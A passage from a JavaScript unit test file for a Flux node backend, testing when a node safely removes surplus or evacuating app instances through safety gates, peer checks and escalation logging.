      expect(decision.giveUp).to.equal(false);
    });

    it('asks no peer anything for an app with no writer', async () => {
      // Nothing to protect and nothing to ask. LOCAL is SECOND-newest here, so
      // this sits exactly where the probe would fire if the rule stopped
      // requiring a writer - a position-0 node would never reach that branch
      // and the test would pass with the guard deleted.
      const probe = sinon.stub(axios, 'get').rejects(new Error('no peer should be probed'));

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        { name: 'a', instances: 2, version: 8, compose: [{ name: 'w', containerData: '/data' }] },
        locations('5.6.7.8:16127', LOCAL, '9.9.9.9:16127'),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(true), liveness: {} },
      );

      expect(decision.giveUp).to.equal(false);
      sinon.assert.notCalled(probe);
    });

    it('asks no peer anything when there is no surplus', async () => {
      const probe = sinon.stub(axios, 'get').rejects(new Error('no peer should be probed'));

      const decision = await advancedWorkflows.reasonToGiveUpApp(
        withWriter,
        locations('5.6.7.8:16127', LOCAL),
        LOCAL,
        { isComponentRunningLocally: sinon.stub().resolves(true), liveness: {} },
      );

      expect(decision.reason).to.equal(advancedWorkflows.GiveUpReason.NONE);
      sinon.assert.notCalled(probe);
    });
  });

  describe('a node held below the instance count stays visible', () => {
    it('escalates a shortness refusal the way a safety refusal is escalated', async () => {
      // The strength test moved INTO the queue ticket, so a short app is now
      // refused before the pass ever consults the safety gate - and the gate is
      // where this used to be counted and escalated. Without carrying that over,
      // a node stuck on an app the fleet can never bring back to strength says
      // nothing louder than an info line, forever.
      const logWarn = sinon.stub(log, 'warn');
      residentialNodeDosService.isEvacuating.returns(true);
      residentialNodeDosService.mayEvacuateApp.returns({
        ok: false, code: 'BELOW_INSTANCE_COUNT', reason: 'app is below its instance count (2/3); its turn starts again',
      });
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', LOCAL));

      for (let pass = 0; pass < 12; pass += 1) {
        // eslint-disable-next-line no-await-in-loop
        await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      }

      const escalations = logWarn.getCalls()
        .map((call) => String(call.args[0]))
        .filter((line) => /refused 12 passes running .*BELOW_INSTANCE_COUNT/.test(line));
      expect(escalations, 'twelve passes short and nothing was escalated').to.have.lengthOf(1);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not escalate a node that is merely waiting its turn', async () => {
      // Waiting is this working. Counting it would escalate every evacuating
      // node on its twelfth pass and teach everyone to ignore the warning.
      const logWarn = sinon.stub(log, 'warn');
      residentialNodeDosService.isEvacuating.returns(true);
      residentialNodeDosService.mayEvacuateApp.returns({
        ok: false, code: 'AWAITING_TURN', reason: 'its turn is in 20m',
      });
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', LOCAL));

      for (let pass = 0; pass < 12; pass += 1) {
        // eslint-disable-next-line no-await-in-loop
        await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      }

      const escalations = logWarn.getCalls()
        .map((call) => String(call.args[0]))
        .filter((line) => /refused \d+ passes running/.test(line));
      expect(escalations, 'waiting a turn is not a fault and must not escalate').to.be.empty;
    });
  });

  // An enterprise app is stored as the network carries it: compose empty, the
  // components only in the encrypted blob. The writer the surplus rule protects
  // is one of those components, so the pass has to judge the decrypted spec.
  // Decryption here runs through the real path from a seeded cache entry.
  describe('a surplus enterprise app is judged by the components it runs', () => {
    const appName = 'entapp';
    const hash = 'enthash';
    const identifier = `w_${appName}`;
    const stored = {
      name: appName, version: 8, instances: 2, hash, compose: [], enterprise: 'encryptedblob',
    };
    const decrypted = {
      ...stored, enterprise: '', compose: [{ name: 'w', containerData: 'g:/data' }],
    };
    const cache = fluxCaching.default.enterpriseAppDecryptionCache;

    beforeEach(() => {
      cache.set(hash, decrypted);
      dbHelper.findInDatabase.resolves([stored]);
    });

    afterEach(() => {
      cache.delete(hash);
    });

    it('keeps the newest copy when it is running the writer', async () => {
      sinon.stub(appQueryService, 'listRunningApps').resolves({
        status: 'success', data: [{ Names: [`/flux${identifier}`] }],
      });
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(evacuationSafety.canSafelyRemoveApp);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('trims the second-newest copy when the newest signs that it holds the writer', async () => {
      sinon.stub(appQueryService, 'listRunningApps').resolves({ status: 'success', data: [] });
      peerIdentityService.askSigned.withArgs('9.9.9.9:16127').resolves({
        verdict: peerIdentityService.IdentityVerdict.VERIFIED,
        answer: {
          held: [dockerServiceModule.getAppIdentifier(identifier)],
          purpose: peerIdentityService.AnswerPurpose.HELD_COMPONENTS,
        },
      });
      // LOCAL is second of three: 9.9.9.9 started last.
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', LOCAL, '9.9.9.9:16127'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledWith(appUninstaller.removeAppLocally, appName);
    });

    it('decides nothing about an app whose specification it cannot decrypt', async () => {
      cache.delete(hash);
      sinon.stub(appQueryService, 'listRunningApps').resolves({
        status: 'success', data: [{ Names: [`/flux${identifier}`] }],
      });
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(evacuationSafety.canSafelyRemoveApp);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });
  });

  describe('a copy that can write leaves in one attempt', () => {
    const leavingCopy = require('../../ZelBack/src/services/appLifecycle/leavingCopy');
    const stop = [{ identifier: 'web_appone', folderId: 'fluxweb_appone' }];
    const proven = { proven: true, code: 'PROVEN', reason: 'held' };

    beforeEach(() => {
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
      evacuationSafety.canSafelyRemoveApp.onFirstCall().resolves({
        safe: false, code: 'STOP_REQUIRED', reason: 'stop first', stop,
      });
      evacuationSafety.canSafelyRemoveApp.onSecondCall().resolves({ safe: true, code: 'SYNCED_ELSEWHERE', reason: 'held' });
      sinon.stub(leavingCopy, 'stopAndProve').resolves(proven);
      sinon.stub(leavingCopy, 'giveBack');
      sinon.stub(leavingCopy, 'removed');
      sinon.stub(syncthingFolderStateMachine, 'findSyncedPeer');
      sinon.stub(syncthingFolderStateMachine, 'folderHoldsNothing');
      sinon.stub(registryManager, 'shuttingDownNodes').resolves([]);
    });

    it('removes on the attempt\'s proof and the gate again, on that one pass', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnceWithExactly(leavingCopy.stopAndProve, stop, sinon.match.func);
      sinon.assert.calledTwice(evacuationSafety.canSafelyRemoveApp);
      const { handedBack } = evacuationSafety.canSafelyRemoveApp.secondCall.args[1];
      expect([...handedBack]).to.deep.equal(['web_appone']);
      sinon.assert.calledWith(appUninstaller.removeAppLocally, 'appone');
      sinon.assert.calledOnceWithExactly(leavingCopy.removed, stop);
      sinon.assert.notCalled(leavingCopy.giveBack);
    });

    // From its first safety check to its removal the hand-back holds the app, so
    // nothing runs on the app between the proof and the removal.
    it('hands back as an operation on the app, with the removal a step of it', async () => {
      let heldDuringProof = null;
      let ownerAction = null;
      leavingCopy.stopAndProve.callsFake(async () => {
        heldDuringProof = operationRegistry.get('appone');
        ownerAction = await operationRegistry.submit('appone', 'control', async () => 'ran').catch((error) => error);
        return proven;
      });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      expect(heldDuringProof).to.deep.include({ type: 'giveup' });
      expect(ownerAction).to.be.instanceOf(operationRegistry.OperationRefusedError);
      const { parent } = appUninstaller.removeAppLocally.firstCall.args[5];
      expect(parent).to.deep.include({ key: 'appone', type: 'giveup' });
      expect(operationRegistry.get('appone'), 'the app is free once the hand-back ends').to.equal(null);
    });

    it('leaves an app another operation holds to a later turn, stopping and removing nothing', async () => {
      const token = operationRegistry.acquire('appone', 'backup', 'test');

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      operationRegistry.release('appone', token);

      sinon.assert.notCalled(evacuationSafety.canSafelyRemoveApp);
      sinon.assert.notCalled(leavingCopy.stopAndProve);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('proves a copy by a peer holding it', async () => {
      syncthingFolderStateMachine.findSyncedPeer.resolves({ deviceID: 'PEER' });
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const isHeld = leavingCopy.stopAndProve.firstCall.args[1];

      expect(await isHeld(stop[0])).to.equal(true);
      sinon.assert.notCalled(syncthingFolderStateMachine.folderHoldsNothing);
    });

    it('proves a copy with no synced peer by its holding nothing', async () => {
      syncthingFolderStateMachine.findSyncedPeer.resolves(null);
      syncthingFolderStateMachine.folderHoldsNothing.resolves(true);
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const isHeld = leavingCopy.stopAndProve.firstCall.args[1];

      expect(await isHeld(stop[0])).to.equal(true);
      sinon.assert.calledWithExactly(syncthingFolderStateMachine.folderHoldsNothing, 'fluxweb_appone');
    });

    it('does not prove a copy no peer holds and that holds something', async () => {
      syncthingFolderStateMachine.findSyncedPeer.resolves(null);
      syncthingFolderStateMachine.folderHoldsNothing.resolves(false);
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const isHeld = leavingCopy.stopAndProve.firstCall.args[1];

      expect(await isHeld(stop[0])).to.equal(false);
    });

    it('gives back an attempt that cannot prove, and acts on nothing else that pass', async () => {
      dbHelper.findInDatabase.resolves(installed('appone', 'apptwo'));
      leavingCopy.stopAndProve.resolves({ proven: false, code: 'COPY_NOT_HELD', reason: 'no peer' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      sinon.assert.calledOnceWithExactly(leavingCopy.giveBack, stop);
      sinon.assert.calledOnce(evacuationSafety.canSafelyRemoveApp);
    });

    it('gives back a proven attempt the gate then refuses', async () => {
      evacuationSafety.canSafelyRemoveApp.onSecondCall().resolves({ safe: false, code: 'BELOW_INSTANCE_COUNT', reason: 'short' });
      dbHelper.findInDatabase.resolves(installed('appone', 'apptwo'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      sinon.assert.calledOnceWithExactly(leavingCopy.giveBack, stop);
      sinon.assert.calledTwice(evacuationSafety.canSafelyRemoveApp);
    });

    it('gives back a copy the removal did not remove', async () => {
      appUninstaller.removeAppLocally.resolves(RemovalOutcome.BUSY);

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnceWithExactly(leavingCopy.giveBack, stop);
      sinon.assert.notCalled(leavingCopy.removed);
    });

    it('gives back a copy when the removal throws', async () => {
      appUninstaller.removeAppLocally.rejects(new Error('docker gone'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnceWithExactly(leavingCopy.giveBack, stop);
    });

    it('gives back an attempt that outlived its turn', async () => {
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      daemonServiceUtils.executeCall.withArgs('getBlockCount').resolves({ status: 'success', data: GIVE_UP_PASS.height + GIVE_UP_PASS.period });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      sinon.assert.calledOnceWithExactly(leavingCopy.giveBack, stop);
    });
  });

  describe('a copy no peer holds', () => {
    const strandedIndex = require('../../ZelBack/src/services/appMonitoring/strandedIndex');
    const component = { identifier: 'server_appone', folderId: 'fluxserver_appone', syncMode: 'g' };
    const noPeer = {
      safe: false, code: 'NO_SYNCED_PEER', reason: 'no peer', component,
    };

    beforeEach(() => {
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
      evacuationSafety.canSafelyRemoveApp.resolves(noPeer);
      sinon.stub(strandedIndex, 'repairIfStranded').resolves({ code: 'NOTHING_STRANDED' });
      peerIdentityService.askSigned.resolves({
        verdict: peerIdentityService.IdentityVerdict.VERIFIED,
        answer: { held: [], purpose: peerIdentityService.AnswerPurpose.HELD_COMPONENTS },
      });
    });

    const heldBy = (address) => peerIdentityService.askSigned.withArgs(address).resolves({
      verdict: peerIdentityService.IdentityVerdict.VERIFIED,
      answer: { held: [component.folderId], purpose: peerIdentityService.AnswerPurpose.HELD_COMPONENTS },
    });

    it('asks about the node a peer shows is running the component, FDM or no FDM', async () => {
      heldBy('5.6.7.8:16127');

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnceWithExactly(strandedIndex.repairIfStranded, component.folderId, '5.6.7.8:16127', LOCAL);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does nothing more this pass once a folder has restarted', async () => {
      heldBy('5.6.7.8:16127');
      dbHelper.findInDatabase.resolves(installed('appone', 'apptwo'));
      strandedIndex.repairIfStranded.resolves({ code: 'REFETCHED' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledOnce(evacuationSafety.canSafelyRemoveApp);
    });

    it('goes on to the next app when nothing restarted', async () => {
      heldBy('5.6.7.8:16127');
      dbHelper.findInDatabase.resolves(installed('appone', 'apptwo'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledTwice(evacuationSafety.canSafelyRemoveApp);
    });

    it('leaves a copy alone while no peer shows it runs the component', async () => {
      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(strandedIndex.repairIfStranded);
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('leaves a non-g: copy alone', async () => {
      heldBy('5.6.7.8:16127');
      evacuationSafety.canSafelyRemoveApp.resolves({ ...noPeer, component: { ...component, syncMode: 'r' } });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(strandedIndex.repairIfStranded);
    });

    it('leaves a refusal of any other kind alone', async () => {
      heldBy('5.6.7.8:16127');
      evacuationSafety.canSafelyRemoveApp.resolves({ ...noPeer, code: 'ONLY_HOST' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(strandedIndex.repairIfStranded);
    });
  });

  describe('the safety gate applies to BOTH reasons', () => {
    it('refuses a surplus removal that is not safe', async () => {
      // Before this, surplus removal deleted on an instance count alone - one of
      // the paths that has already destroyed customer volumes.
      //
      // LOCAL is LAST, so it is the junior instance and SURPLUS actually fires.
      // Third of four made this node the second-newest, reasonToGiveUpApp
      // returned giveUp: false, and the pass never reached the safety gate at
      // all - the test went green with the whole gate deleted.
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
      evacuationSafety.canSafelyRemoveApp.resolves({ safe: false, reason: 'no connected peer holds it' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledWith(evacuationSafety.canSafelyRemoveApp, 'appone');
      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('performs a surplus removal that is safe', async () => {
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledWith(appUninstaller.removeAppLocally, 'appone');
    });

    it('asks the safety gate whether this node is the elected primary', async () => {
      // The gate refuses to hand back a `g:` app from under its primary - the
      // node writing to the volume - but it can only do that if the pass gives
      // it a way to ask. Without this the check defaults off and the primary
      // leaves mid-write.
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const { isElectedPrimary } = evacuationSafety.canSafelyRemoveApp.firstCall.args[1];
      expect(isElectedPrimary).to.be.a('function');
      // No election has run in this pass, so the honest answer is "cannot say".
      // It must not be false: an election that has never run and an election
      // that has named another node are the difference between keeping a
      // volume and deleting it out from under its writer.
      expect(isElectedPrimary('appone')).to.equal(null);
    });

    it('gives the safety gate the walk that finds a connected peer holding the data', async () => {
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const { findSyncedPeer } = evacuationSafety.canSafelyRemoveApp.firstCall.args[1];
      expect(findSyncedPeer).to.equal(syncthingFolderStateMachine.findSyncedPeer);
    });

    it('tells the safety gate which components are running on this node', async () => {
      // The local half of the primary question. A node not running the g:
      // component cannot be the one writing, and that needs no FDM - which is
      // what stops a load-balancer outage stalling the trim fleet-wide.
      const appQueryService = require('../../ZelBack/src/services/appQuery/appQueryService');
      sinon.stub(appQueryService, 'listRunningApps').resolves({
        status: 'success',
        data: [{ Names: ['/fluxserver_appone'] }, { Names: ['/zelolderapp'] }],
      });
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const { isComponentRunningLocally } = evacuationSafety.canSafelyRemoveApp.firstCall.args[1];
      expect(await isComponentRunningLocally('server_appone')).to.equal(true);
      // The pre-rename prefix is four characters, not five.
      expect(await isComponentRunningLocally('olderapp')).to.equal(true);
      expect(await isComponentRunningLocally('server_someotherapp')).to.equal(false);
    });

    it('names the devices of the nodes that have announced a shutdown', async () => {
      // A peer shutting down still reads as a complete, connected copy until its
      // syncthing stops; the safety check has to be told which peers those are.
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
      sinon.stub(registryManager, 'shuttingDownNodes').resolves(['5.6.7.8:16127']);
      sinon.stub(syncthingService, 'getConfigDevices').resolves([
        { name: '5.6.7.8:16127', deviceID: 'DEV-LEAVING' },
        { name: '9.9.9.9:16127', deviceID: 'DEV-STAYING' },
      ]);

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const { shuttingDownDevices } = evacuationSafety.canSafelyRemoveApp.firstCall.args[1];
      expect([...(await shuttingDownDevices())]).to.deep.equal(['DEV-LEAVING']);
    });

    it('treats an unreadable container list as "running here" rather than "not running"', async () => {
      // Answering "not running" on a list this node could not read would route
      // every app straight past the primary check - the exact shape of the
      // defect being closed.
      const appQueryService = require('../../ZelBack/src/services/appQuery/appQueryService');
      sinon.stub(appQueryService, 'listRunningApps').resolves({ status: 'error', data: 'docker down' });
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      const { isComponentRunningLocally } = evacuationSafety.canSafelyRemoveApp.firstCall.args[1];
      expect(await isComponentRunningLocally('anything_atall')).to.equal(true);
    });

    describe('a refusal that will not stop is a stuck node, and says so', () => {
      // fluxEventBus is disabled on a real node (config.testEventStream is
      // false), so the giveUp:safety event is a harness signal and nothing
      // reads it in production. The log is the whole of what an operator sees,
      // and a first refusal and a hundredth read identically at info.
      // The refusal counter is module state keyed by app name, so each of these
      // holds its own app: sharing one would make them depend on running order.
      it('logs the first refusals at info, and escalates once they persist', async () => {
        dbHelper.findInDatabase.resolves(installed('escalateapp'));
        const logInfo = sinon.stub(log, 'info');
        const logWarn = sinon.stub(log, 'warn');
        registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
        evacuationSafety.canSafelyRemoveApp.resolves({
          safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds fluxappone in full',
        });

        for (let pass = 0; pass < 12; pass += 1) {
          // eslint-disable-next-line no-await-in-loop
          await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
        }

        const escalations = logWarn.getCalls()
          .map((c) => String(c.args[0]))
          .filter((m) => m.includes('passes running'));
        expect(escalations).to.have.lengthOf(1);
        expect(escalations[0]).to.contain('12 passes running');
        expect(escalations[0]).to.contain('NO_SYNCED_PEER');
        // and the quiet ones stayed quiet
        expect(logInfo.getCalls().filter((c) => String(c.args[0]).includes('not safe'))).to.have.lengthOf(11);
      });

      it('never removes the app, however long it has been refused', async () => {
        dbHelper.findInDatabase.resolves(installed('neverremoveapp'));
        // Every reason the gate refuses is a reason removing would be wrong:
        // the peers really are incomplete, so this copy is one of the few that
        // is not, or this node cannot see them, which is not evidence about
        // them. A surplus app is over-served, not down - nothing about it is
        // urgent enough to delete on evidence we have just said we lack.
        registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
        evacuationSafety.canSafelyRemoveApp.resolves({
          safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds it',
        });

        for (let pass = 0; pass < 40; pass += 1) {
          // eslint-disable-next-line no-await-in-loop
          await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
        }

        sinon.assert.notCalled(appUninstaller.removeAppLocally);
      });

      it('starts counting again once the app can be given up', async () => {
        dbHelper.findInDatabase.resolves(installed('resetapp'));
        const logWarn = sinon.stub(log, 'warn');
        registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
        evacuationSafety.canSafelyRemoveApp.resolves({
          safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds it',
        });
        for (let pass = 0; pass < 11; pass += 1) {
          // eslint-disable-next-line no-await-in-loop
          await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
        }

        // One clean pass, then refusals resume: the run is broken, so the next
        // escalation is a fresh twelve rather than the very next pass.
        evacuationSafety.canSafelyRemoveApp.resolves({ safe: true, code: 'STATELESS', reason: 'peer holds it' });
        await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
        evacuationSafety.canSafelyRemoveApp.resolves({
          safe: false, code: 'NO_SYNCED_PEER', reason: 'no connected peer holds it',
        });
        await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

        expect(logWarn.getCalls().map((c) => String(c.args[0])).filter((m) => m.includes('passes running')))
          .to.have.lengthOf(0);
      });

    });

    it('gives up a surplus app while another app is being installed', async () => {
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));
      const install = await installInFlight('otherapp');

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      await install.finish();

      sinon.assert.calledWith(appUninstaller.removeAppLocally, 'appone');
    });

    it('does not record a departure for a removal that was refused', async () => {
      // A removal or install can take the node while the pass is deciding, and
      // removeAppLocally then answers BUSY having removed nothing. Recording it
      // would spend the departure interval on an app this node still holds.
      const logWarn = sinon.stub(log, 'warn');
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      appUninstaller.removeAppLocally.resolves(RemovalOutcome.BUSY);

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledWith(appUninstaller.removeAppLocally, 'appone');
      sinon.assert.notCalled(residentialNodeDosService.noteEvacuated);
      expect(logWarn.getCalls().map((c) => String(c.args[0])).filter((m) => m.includes('locally removed'))).to.be.empty;
    });

    it('runs one pass at a time', async () => {
      // The scanner starts the pass without awaiting it, so the next one can be
      // due while this one is still deciding. Two passes deciding against the
      // same installed-app list would make two departures.
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      let answerSafety;
      let reachedSafety;
      const deciding = new Promise((resolve) => { reachedSafety = resolve; });
      evacuationSafety.canSafelyRemoveApp.onFirstCall().callsFake(function heldSafetyAnswer() {
        reachedSafety();
        return new Promise((resolve) => { answerSafety = resolve; });
      });

      const first = advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);
      await deciding;

      await advancedWorkflows.checkAndRemoveApplicationInstance({ ...GIVE_UP_PASS, height: GIVE_UP_PASS.height + 1 });
      sinon.assert.calledOnce(evacuationSafety.canSafelyRemoveApp);

      answerSafety({ safe: true, reason: 'peer holds it' });
      await first;
      sinon.assert.calledOnce(appUninstaller.removeAppLocally);

      // and the lock is released for the next pass
      await advancedWorkflows.checkAndRemoveApplicationInstance({ ...GIVE_UP_PASS, height: GIVE_UP_PASS.height + 2 });
      sinon.assert.calledTwice(evacuationSafety.canSafelyRemoveApp);
    });

    it('refuses an evacuation removal that is not safe', async () => {
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      evacuationSafety.canSafelyRemoveApp.resolves({ safe: false, reason: 'no connected peer holds it' });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('performs an evacuation removal that is safe and records it', async () => {
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledWith(appUninstaller.removeAppLocally, 'appone');
      sinon.assert.calledWith(residentialNodeDosService.noteEvacuated, 'appone');
    });

    it('judges the evacuation turn on the signed holders, its own collateral and key, and the due blocks\' times', async () => {
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledWith(registryManager.signedHoldersOf, 'appone', GIVE_UP_PASS.time * 1000, networkStateService.getFluxnodeBySocketAddress);
      sinon.assert.calledWith(residentialNodeDosService.mayEvacuateApp, HOLDERS, OWN, 3, {
        timeMs: GIVE_UP_PASS.time * 1000, previousTimeMs: GIVE_UP_PASS.previousTime * 1000,
      });
    });

    it('does not hand back once the chain has reached the next pass', async () => {
      // The next holder to own a turn decides no sooner than the pass after
      // next, and the removal's announcement is given the whole pass before it.
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      const dueHeight = Math.floor(GIVE_UP_PASS.height / GIVE_UP_PASS.period) * GIVE_UP_PASS.period;
      daemonServiceUtils.executeCall.withArgs('getBlockCount')
        .resolves({ status: 'success', data: dueHeight + GIVE_UP_PASS.period });
      const published = sinon.spy(fluxEventBus, 'publish');

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
      sinon.assert.calledWith(published, 'giveUp:decisionStale', { appName: 'appone', dueHeight, tip: dueHeight + GIVE_UP_PASS.period });
    });

    it('hands back while the chain is a block short of the next pass', async () => {
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      const dueHeight = Math.floor(GIVE_UP_PASS.height / GIVE_UP_PASS.period) * GIVE_UP_PASS.period;
      daemonServiceUtils.executeCall.withArgs('getBlockCount')
        .resolves({ status: 'success', data: dueHeight + GIVE_UP_PASS.period - 1 });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.calledWith(appUninstaller.removeAppLocally, 'appone');
    });

    it('does not hand back when the chain height cannot be read', async () => {
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      daemonServiceUtils.executeCall.withArgs('getBlockCount').resolves({ status: 'error', data: { message: 'down' } });

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(appUninstaller.removeAppLocally);
    });

    it('does not record an evacuation when the removal was a surplus', async () => {
      registryManager.appLocation.resolves(locations('5.6.7.8:16127', '9.9.9.9:16127', '8.8.8.8:16127', LOCAL));

      await advancedWorkflows.checkAndRemoveApplicationInstance(GIVE_UP_PASS);

      sinon.assert.notCalled(residentialNodeDosService.noteEvacuated);
    });
  });

  describe('standing down to hand a g: app back', () => {
    const dockerService = require('../../ZelBack/src/services/dockerService');
    const STOPPED = { reachable: true, indeterminate: false, running: false };
    let stopStub;
    let actualStub;

    beforeEach(() => {
      // the reconciler's stop, which returns once its pass has run, then docker's word
      stopStub = sinon.stub(appReconciler, 'setControllerDesiredAndWait').resolves(true);
      actualStub = sinon.stub(appReconciler, 'dockerActual').resolves(STOPPED);
      residentialNodeDosService.isEvacuating.returns(true);
      registryManager.appLocation.resolves(locations(LOCAL, '5.6.7.8:16127', '9.9.9.9:16127'));
      evacuationSafety.canSafelyRemoveApp.resolves({
        safe: false,
        code: 'STAND_DOWN_REQUIRED',
        reason: 'stop the component first',
        standDown: ['server_appone'],
      });
    });

    it('stops the component instead of removing the app', async () => {
